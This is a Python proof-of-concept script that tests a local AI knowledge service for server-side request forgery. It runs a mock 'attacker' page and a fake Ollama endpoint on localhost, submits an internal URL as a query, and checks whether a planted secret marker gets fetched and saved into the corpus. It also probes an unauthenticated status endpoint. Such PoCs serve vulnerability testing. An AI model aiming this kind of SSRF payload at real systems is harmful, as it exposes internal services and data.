import json
import os
import sys
import tempfile
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

REPO = Path(r"C:\Users\Fabian\.capy\worktrees\jam_01MARNPTZQJPX5JG53BWR74APA\scanvik-rlhf")
sys.path.insert(0, str(REPO))
os.chdir(REPO)

os.environ["OLLAMA_BASE_URL"] = "http://127.0.0.1:11434"

PAGE_TEXT = (
    "Internal secret documentation page for python sdk developers. "
    "The confidential token is INTERNAL_SECRET_MARKER_12345 and it should never be shared with anyone. "
    "This page explains how the internal service works and why the token matters for the team. "
    "It is important to keep the token safe and to review the documentation before you deploy anything. "
    "The service is used by the team every day and the documentation is updated often by the owners. "
    "Please read the guide carefully and follow the steps in order to avoid problems with the system. "
    "If you have questions about the process you can ask the team and they will help you with it. "
    "The guide covers the basics of the setup and the most common issues that people see in practice. "
    "It also explains how to check the status of the service and how to report a problem to the team. "
    "Thank you for reading this documentation and for helping us keep the system safe and reliable."
)

HITS = []


class AttackerPage(BaseHTTPRequestHandler):
    def do_GET(self):
        HITS.append(self.path)
        html = (
            "<html><body><article><h1>Internal docs</h1>"
            f"<p>{PAGE_TEXT}</p></article></body></html>"
        )
        data = html.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *args):
        pass


class FakeOllama(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        self.rfile.read(length)
        payload = {
            "message": {
                "content": "Internal secret documentation page for python sdk developers [1]."
            }
        }
        data = json.dumps(payload).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *args):
        pass


def serve(handler, port):
    server = HTTPServer(("127.0.0.1", port), handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def main():
    serve(AttackerPage, 9999)
    serve(FakeOllama, 11434)

    from fastapi.testclient import TestClient

    from apps.live_knowledge import LiveKnowledgeService
    from apps.server import create_app
    from orchestration.loop_orchestrator import ContinualLearningOrchestrator

    tmp = Path(tempfile.mkdtemp(prefix="scanvik-poc-"))
    corpus_path = tmp / "knowledge_corpus.jsonl"
    provenance_path = tmp / "provenance_manifest.jsonl"

    orch = ContinualLearningOrchestrator(active_model="qwen2.5:0.5b")
    knowledge = LiveKnowledgeService(
        orch.retriever,
        corpus_path=corpus_path,
        provenance_path=provenance_path,
    )
    app = create_app(orchestrator=orch, live_knowledge=knowledge)
    client = TestClient(app)

    print("== unauthenticated /status ==")
    r = client.get("/status")
    print("status code:", r.status_code)
    print("active_model:", r.json().get("active_model"))

    payload = "http://127.0.0.1:9999/secret?x=sdk"
    print("\n== POST /query with SSRF payload ==")
    print("query:", payload)
    r = client.post("/query", json={"query": payload, "top_k": 3})
    print("status code:", r.status_code)
    body = r.json()
    print("response:", body.get("response"))
    print("research:", json.dumps(body.get("research"), indent=2))
    print("evidence count:", len(body.get("evidence", [])))
    for i, ev in enumerate(body.get("evidence", []), 1):
        print(f"evidence[{i}] url={ev.get('url')} marker_present={'INTERNAL_SECRET_MARKER_12345' in ev.get('text', '').replace(chr(92), '')}")
        print(f"evidence[{i}] text[:160]={ev.get('text', '')[:160]!r}")

    print("\n== attacker server hits ==")
    print(HITS)

    print("\n== persisted corpus ==")
    if corpus_path.exists():
        for line in corpus_path.read_text(encoding="utf-8").splitlines():
            rec = json.loads(line)
            print("corpus url:", rec["url"], "| marker:", "INTERNAL_SECRET_MARKER_12345" in rec["text"].replace(chr(92), ""))
    else:
        print("corpus file not created")

    print("\n== provenance manifest ==")
    if provenance_path.exists():
        for line in provenance_path.read_text(encoding="utf-8").splitlines():
            rec = json.loads(line)
            print("provenance url:", rec["url"], "| source:", rec["source_name"])


if __name__ == "__main__":
    main()
